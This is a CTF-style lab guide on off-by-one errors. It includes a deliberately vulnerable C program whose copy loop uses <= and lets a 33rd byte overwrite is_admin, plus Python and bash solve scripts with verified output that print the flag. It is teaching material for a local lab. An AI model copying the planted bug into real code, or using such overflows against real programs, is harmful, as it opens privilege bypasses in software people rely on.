# Off-by-one errors

> **Category:** PWN · Memory errors · **Difficulty:** Beginner · **Owner:** P3 · **Lab demo:** `solves/s17_off_by_one.py` (verified ✔, see [RESULTS.md](../../scripts/lab/RESULTS.md))
> **Related:** [Stack variable overwrite](../stack-variable-overwrite/README.md) · [Heap overflow (adjacent chunk corruption)](../heap-overflow/README.md)
> **Practice first:** exercise P17 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview

- **What:** A bounds check that is one too generous (`<=` instead of `<`, forgetting the terminating NULL) writes one byte past a buffer, into a neighbouring variable or pointer.
- **Objective:** Use that single byte to change a decision (flag, length) or a pointer's lowest byte.
- **Concepts:** Loop bounds, string terminators, struct layout.
- **Typical difficulty:** Beginner (variables) to Advanced (one NULL byte into heap metadata or saved rbp).

## Recognition

- `for (i = 0; i <= N; i++)`, `buf[len] = 0` after reading `len` bytes, `strncpy` + manual terminator.
- Struct fields right after a fixed-size array.

## Prerequisites

- Struct members are laid out in order (with padding).
- Mitigations (canary, PIE, RELRO) don't stop changes to data.

## Tools

| Tool | When / why | Key command |
|---|---|---|
| pwntools | Drive the menu, pack addresses | `io.sendlineafter(b'> ', b'1')` |
| objdump / Ghidra | Read vuln(): buffer size, input call, win() | `objdump -d -M intel ./chall \| less` |
| gdb + pwndbg/GEF | See registers/stack at the crash, check offsets | `gdb ./chall` → `cyclic 200` → `r` → `cyclic -l $rsp` |
| checksec | Which protections are on | `checksec --file=./chall` |

### Scripts and automation

- `challenges/pwn/scripts/pwn_triage.py ./chall` (protections, dangerous calls, win symbols, gadgets, suggested technique)

## Solving workflow

1. Find the loop or terminator that goes one past the end.
2. Identify what lives in the next byte.
3. Choose the byte value that helps you (non-zero flag, smaller pointer, longer length).

**If that fails:**
- Next byte is the low byte of saved rbp → off-by-one NULL shifts the caller's frame (pivot).
- Heap: poison null byte clears PREV_INUSE → overlapping chunks.

## Worked example (verified in the local lab)

All protections on. A username loop copies up to 33 bytes into `name[32]`, followed by `is_admin`.

Challenge files (`public/17/`): `17_off_by_one.c`, `chall`, `common.h`, `flag.txt`

<!-- BEGIN lab-source src/17_off_by_one.c -->
_Vulnerable code: `challenges/pwn/scripts/lab/src/17_off_by_one.c`_

```c
#define WITH_FLAG_FUNCTION
#include "common.h"
/* Off-by-one: the copy loop uses <= instead of <, writing one byte past name[] into is_admin. */
struct account { char name[32]; int is_admin; };
int main(void) {
    struct account a = { .is_admin = 0 };
    setup();
    printf("Username (max 32): ");
    for (int i = 0; i <= 32; i++) {                                                 /* BUG: <= */
        int ch = getchar();
        if (ch == '\n' || ch == EOF) break;
        a.name[i] = (char)ch;
    }
    if (a.is_admin) print_flag(); else puts("Welcome, regular user.");
    return 0;
}
```
<!-- END lab-source src/17_off_by_one.c -->

<!-- BEGIN demo-code s17 -->
_File: `challenges/pwn/scripts/lab/solves/s17_off_by_one.py`_

```python
"""17 Off-by-one: the loop copies up to 33 bytes into name[32]; the 33rd lands in is_admin."""
from common import start, chall, step, show, done, find_flag, protections

elf, _, _ = chall("17")
show("protections", protections(elf))
step("All mitigations are on, and none of them matter: the bug changes a variable, not control flow")
_, io = start("17")
io.sendlineafter(b"32): ", b"A" * 32)
show("32 bytes", io.recvall(timeout=2).strip())
_, io = start("17")
io.sendlineafter(b"32): ", b"A" * 32 + b"\x01")
out = io.recvall(timeout=2)
show("33 bytes", out)
done(find_flag(out))
```
<!-- END demo-code s17 -->

Output of the verified run:

<!-- BEGIN demo-output s17 -->
```text
$ python3 solves/s17_off_by_one.py
protections: arch=amd64 RELRO=Full canary=True NX=True PIE=True
[*] All mitigations are on, and none of them matter: the bug changes a variable, not control flow
    32 bytes: b'Welcome, regular user.'
    33 bytes: b'FLAG{less_than_or_equal_is_one_too_many}\n\n'
[+] FLAG: FLAG{less_than_or_equal_is_one_too_many}
```
<!-- END demo-output s17 -->

**Why it works:** the 33rd byte lands in the low byte of `is_admin`, which makes it non-zero.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s17 -->
_File: `challenges/pwn/scripts/lab/solves/s17_off_by_one.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 17 Off-by-one from a Kali terminal: 32 name bytes are fine, the 33rd lands in is_admin.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
N=17; cd ../public/$N
checksec --file=chall 2>&1 | grep -E 'RELRO|Canary|PIE'
{ printf 'A%.0s' {1..32}; echo; } | ./chall; echo
{ printf 'A%.0s' {1..32}; printf '\x01\n'; } | ./chall | tee /tmp/o$N
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o$N | head -1)"
```
<!-- END demo-kali s17 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s17 -->
```text
$ bash solves/s17_off_by_one.sh
RELRO:      Full RELRO
    Stack:      Canary found
    PIE:        PIE enabled
Username (max 32): Welcome, regular user.

Username (max 32): FLAG{less_than_or_equal_is_one_too_many}

[+] FLAG: FLAG{less_than_or_equal_is_one_too_many}
```
<!-- END demo-kali-output s17 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends

- Assuming mitigations make it unexploitable.
- Sending a newline as the 33rd byte (the loop stops on it).

### Advanced techniques and variations

- Off-by-one into saved rbp (classic Phrack technique).
- Poison null byte heap attacks.

## Quick reference

| Clue / situation | First action |
|---|---|
| `<=` in a copy loop | One byte into the next field |
